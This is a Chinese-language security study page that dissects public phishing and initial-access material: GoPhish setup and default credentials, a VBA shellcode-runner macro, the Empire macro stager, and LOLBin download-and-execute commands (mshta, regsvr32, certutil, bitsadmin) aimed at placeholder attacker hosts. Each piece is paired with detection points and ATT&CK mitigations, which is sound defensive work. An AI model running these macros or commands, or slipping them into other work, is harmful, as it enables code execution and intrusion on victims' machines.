# 钓鱼与初始访问：GoPhish、Office 宏与下载执行文档拆解

本页拆解 [Gophish README](../Gophish/README.md)、[Empire：Office Macro](../Empire/docs/stagers/office-macro.md)、[PayloadsAllTheThings：Office - Attacks](<../PayloadsAllTheThings/Office - Attacks.md>) 与 [Windows - Download and Execute](<../PayloadsAllTheThings/Windows - Download and Execute.md>)，并对照 [ATT&CK T1566 Phishing](../MITRE-ATTACK/网页转换稿/T1566.md)。目标是把“交付—诱饵—用户执行—后续进程”每一环的可观察点说清。命令与 VBA 均来自公开文档，只作阅读材料；演练只应对已获授权的组织成员进行，不向真实用户或外部邮箱投递。

## 1. GoPhish：部署与初始口令

`Gophish/README.md` 原文说明它是面向企业与渗透测试者的开源钓鱼框架，用于搭建演练与安全意识培训。原文“Setup”段落给出的启动输出示例（原样摘录）：

```text
time="2020-07-29T01:24:08Z" level=info msg="Please login with the username admin and the password 4304d5255378177d"
```

注释（本库补写）：

- 管理界面默认监听 `https://localhost:3333`，首次启动时在日志中打印随机初始口令；原文注明 **v0.10.1 之前** 的版本默认账号 `admin`、口令 `gophish`。这句话同时意味着：测试环境中若版本较旧或口令未改，管理端本身就是一个暴露面。演练部署应把管理端口限制在回环/管理网，首次登录即改口令，并记录版本号。
- 原文给出的构建要求为 Go v1.10+、`go build` 生成二进制；也有官方 Docker 镜像与各平台发行包。文档站点在原文链接的 `getgophish.com/documentation`，仓库内没有完整文档正文，本目录只保存 README 与 LICENSE。
- 检测/审计视角：钓鱼演练会涉及新建邮件模板、发送配置（SMTP）、落地页与目标列表；从防守方看，对应的观测是外部邮件网关的批量相似邮件、新注册域名的链接、凭证提交页面的表单外发，以及演练结束后的填报与删除流程。GoPhish 本身的具体数据表与日志字段不在本 README 中，使用前查对应版本文档；不要凭本项目名称直接把它当作攻击工具拦截，它常被授权演练使用。

## 2. Office 宏：VBA 声明与 Shellcode Runner 片段

来源：`PayloadsAllTheThings/Office - Attacks.md` 第 55–100 行“Office Macro execute WinAPI”。原文先说明 VBA 调 Win32 函数的声明形式：64 位 Office 需在 `Declare` 与 `Function` 间加 `PtrSafe`；随后给出一个简化的 Shellcode Runner 示例（上游原文，`buf = Array(252, ...)` 为原文省略写法，不是可直接运行的完整载荷）：

```VBA
Private Declare PtrSafe Function VirtualAlloc Lib "Kernel32.dll" (ByVal lpAddress As Long, ByVal dwSize As Long, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "Kernel32.dll" (ByVal lDestination As LongPtr, ByRef sSource As Any, ByVal lLength As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "KERNEL32.dll" (ByVal SecurityAttributes As Long, ByVal StackSize As Long, ByVal StartFunction As LongPtr, ThreadParameter As LongPtr, ByVal CreateFlags As Long, ByRef ThreadId As Long) As LongPtr

Sub WinAPI()
    Dim buf As Variant
    Dim addr As LongPtr
    Dim counter As Long
    Dim data As Long

    buf = Array(252, ...)

    addr = VirtualAlloc(0, UBound(buf), &H3000, &H40)

    For counter = LBound(buf) To UBound(buf)
        data = buf(counter)
        res = RtlMoveMemory(addr + counter, data, 1)
    Next counter
    res = CreateThread(0, 0, addr, 0, 0, 0)

End Sub
```

逐项说明（语法含义引自 VBA/VirtualAlloc 公开定义，分析为本库补写）：

- `Private Declare PtrSafe Function ... Lib "Kernel32.dll"`：从 `Kernel32.dll` 导入函数；`PtrSafe` 表示声明适用于 64 位 Office，缺失时 64 位宿主会报编译错误。`LongPtr` 在 32 位 Office 等价 `Long`、64 位为 `LongLong`，用于承载指针/句柄。
- `VirtualAlloc(0, UBound(buf), &H3000, &H40)`：`&H3000` = `MEM_COMMIT(0x1000) | MEM_RESERVE(0x2000)`，`&H40` = `PAGE_EXECUTE_READWRITE`。原文用 `UBound(buf)` 作为大小，若 `buf` 是 0 起始数组，实际少算一个元素；这是示例写法，真实分配应使用字节长度（本库注）。
- `RtlMoveMemory(addr + counter, data, 1)`：逐字节把 `buf` 写入分配区；`addr + counter` 依赖 `LongPtr` 指针运算。
- `CreateThread(0, 0, addr, 0, 0, 0)`：在宿主进程（`WINWORD.EXE`/`EXCEL.EXE`）内创建线程执行缓冲区；参数类型未按 `CreateThread` 原型精确声明（如 `lpThreadId` 指针），在 64 位下可能出错，属于原文示例的简化。
- 依赖与前提：宏必须启用（受保护视图/宏安全策略放行），`VBA` 工程可运行；受信任位置、组策略“禁用所有宏”或 ASR 规则会阻断。检测点：Office 进程直接调用 `VirtualAlloc` 可执行内存、`CreateThread`；宏编译/加载事件；Office 派生异常子进程或网络连接。原始记录不提供对特定 Office 版本或防护配置的有效性数据。

Empire 的 [Office Macro Stager](../Empire/docs/stagers/office-macro.md) 把同一思路工程化（原文流程）：生成 stage0 启动器（应用 `Bypasses`、Base64、可选 PowerShell 混淆）→ 按约 50 字符切块拼进 VBA 字符串 → 绑定 `AutoOpen`/`AutoClose` 或 `Workbook_Open`/`Workbook_BeforeClose` → `CreateObject("WScript.Shell").Run(...)` 执行；`OutlookEvasion` 开启时先做 WMI 与磁盘大小检查，命中沙箱则 `End`。`multi/macro` 用 `#If Mac Then` 同时携带 Windows PowerShell 与 Mac Python 分支，并可配置 `PixelTrackURL` 标记打开文档的 OS 版本。检测时重点关注宏代码中长字符串拼接、`WScript.Shell` 与生命周期 `Sub` 名称，以及 `Win32_Process.Create` 的 WMI 调用（Windows 分支）。

## 3. 下载与执行：LOLBin 命令片段

来源：`PayloadsAllTheThings/Windows - Download and Execute.md`。以下四段原样摘录，`http://webserver`、`\\webdavserver` 等是文档占位符：

```powershell
mshta http://webserver/payload.hta
```

```powershell
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```powershell
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

```powershell
bitsadmin /transfer mydownloadjob /download /priority normal http://<attackerIP>/xyz.exe C:\Users\%USERNAME%\AppData\local\temp\xyz.exe
```

逐项说明（参数含义与检测为本库补写）：

- `mshta http://…/payload.hta`：`mshta.exe` 直接打开远程 HTA，由 `mshtml` 解析执行脚本；原文还列出 `mshta vbscript:Close(Execute("GetObject(""script:http://…/payload.sct"")"))` 与 UNC 路径两种形式。前提是目标可解析并访问该 URL/共享；检测看 `mshta.exe` 命令行含 `http`/`https`/UNC 路径，以及其子进程或网络连接。Windows 更新可能限制标记为 Mark-of-the-Web 的远程 HTA，具体版本需核对。
- `regsvr32 /u /n /s /i:http://…/payload.sct scrobj.dll`（“Squiblydoo”）：`/s` 静默、`/n` 不调用 `DllRegisterServer`、`/i` 把 URL 传给 `scrobj.dll` 作为脚本组件；`/u` 原为反注册，但组合后实际执行远程 scriptlet。命令行同时出现 `regsvr32`、`scrobj.dll` 与远程 URL 是可靠特征。
- `certutil` 两条命令：`-urlcache -split -f` 下载到本地并拆分保存，`-decode` 将 Base64 文件解码为可执行文件，随后直接运行。检测看 `certutil.exe` 的 `-urlcache`、`-decode`、`-verifyctl` 等参数与外联；合法 PKI 运维也会用 certutil，需要结合 URL 与后续执行。
- `bitsadmin /transfer … http://… C:\Users\…\Temp\xyz.exe`：经 BITS 服务下载到用户临时目录，后台传输可断续续传；检测看 `bitsadmin.exe` 的 `/transfer` 与 `/download`，以及 BITS 客户端事件。`%USERNAME%` 与 `<attackerIP>` 是占位符。
- 同页还列出 `rundll32`（含 `javascript:` 与 `mshtml` 组合）、`regasm`/`regsvc`、`odbcconf`、`msbuild` 以及 `DownloadString`、`Invoke-Expression` 等 PowerShell 形式；它们共同构成“签名系统二进制代理执行”，对应 [ATT&CK T1218](../MITRE-ATTACK/网页转换稿/T1218.md)。[Windows - Defenses](<../PayloadsAllTheThings/Windows - Defenses.md>) 与 [Initial Access](<../PayloadsAllTheThings/Initial Access.md>) 提供 AppLocker/WDAC 等限制思路（后者的“Payloads / Binary Files / Code Execution Files / Embedded Files / Code Signing”分类可用于梳理投递物类型）。

## 4. 检测与缓解：ATT&CK T1566

[ATT&CK T1566 转换稿](../MITRE-ATTACK/网页转换稿/T1566.md) 的缓解项包括 `M1049` 反恶意软件隔离可疑文件、`M1031` 网络入侵防御拦截或清除恶意附件与链接、`M1021` 限制可执行附件类型（`.scr`、`.exe`、`.pif`、`.cpl` 等）、`M1054` 配置 SPF/DKIM/DMARC 邮件认证、`M1017` 用户培训、`M1047` 审计。检测策略 DET0070 的描述强调把**邮件元数据、文件创建与进程执行、网络连接**按时间关联：收件后是否出现 Office 启动宏或新进程、是否写入临时目录、是否随即外联。单一告警（如“用户收到了外部邮件”）不能说明钓鱼执行成功。

落地检查表（本库补写）：

| 阶段 | 可观察点 | 常见误报/说明 |
| --- | --- | --- |
| 投递 | 邮件网关日志、发件域 SPF/DKIM/DMARC 结果、相似域名注册 | 营销邮件与正常外部发件也会失败认证 |
| 打开 | Office 文档来自 Internet 区域、受保护视图、宏启用提示与宏日志 | 业务模板宏与签名宏需白名单 |
| 执行 | Office 派生 `powershell.exe`/`wscript.exe`/`mshta.exe`，WMI 创建进程，`CreateThread`/`VirtualAlloc` 行为 | 合法加载项与插件也可能派生进程，需看命令行与签名 |
| 外联 | 新域名/低信誉 IP 的 HTTP(S)、WebDAV、UNC 访问 | 云服务与 CDN 可复用域名 |

- **来源声明**：GoPhish 初始口令与版本说明来自其 README；VBA 与命令片段来自 PayloadsAllTheThings `46208ca8`；宏生成流程来自 Empire `51d6a6a5`；缓解/检测项来自 ATT&CK T1566。
- **本库补写**：参数解释、前提与检测线索、落地表。未发送钓鱼邮件，也未在 Office 中运行宏。
- **关联**：[初始访问与多阶段利用](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/README.md)、[ATT&CK T1218](../MITRE-ATTACK/网页转换稿/T1218.md)、[YARA 文件规则](../../../../检测响应/YARA文件规则/README.md)（邮件与恶意文档规则见其目录）、[Sigma 规则](../../../../检测响应/Sigma规则/README.md)、[Windows 审计证据](../../../../检测响应/Windows审计证据/README.md)。
